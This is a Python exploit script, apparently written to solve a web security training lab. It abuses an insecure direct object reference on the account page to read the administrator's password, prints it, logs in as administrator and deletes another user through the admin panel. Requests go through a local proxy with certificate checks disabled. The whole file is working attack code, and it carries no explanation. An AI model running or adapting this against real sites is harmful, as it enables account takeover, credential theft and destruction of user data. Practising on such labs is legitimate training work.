import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def get_csrf_token(s,url):
	r=s.get(url+'/my-account',verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find('input',{'name':'csrf'})['value']
	return csrf

def access_control(s,url):
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		res=s.get(url+'/my-account?id=administrator',verify=False,proxies=proxies)
		soup=BeautifulSoup(res.text,'html.parser')
		password=soup.find('input',{'name':'password'})['value']
		print(password)
		response=s.get(url+'/logout',verify=False,proxies=proxies)
		if "200" in str(response.status_code):
			csrf=get_csrf_token(s,url)
			data={'csrf':csrf,'username':'administrator','password':password}
			r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
			r=s.get(url+'/admin/delete?username=carlos',verify=False,proxies=proxies)
			response=s.get(url+'/admin',verify=False,proxies=proxies)
			if "carlos" not in response.text:
				print("[+] Successfully deleted user Carlos")
			else:
				print("[-] Not successful exploit")
		else:
			print("[-] Logout not successful")
	else:
		print("[-] Failed to login")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)

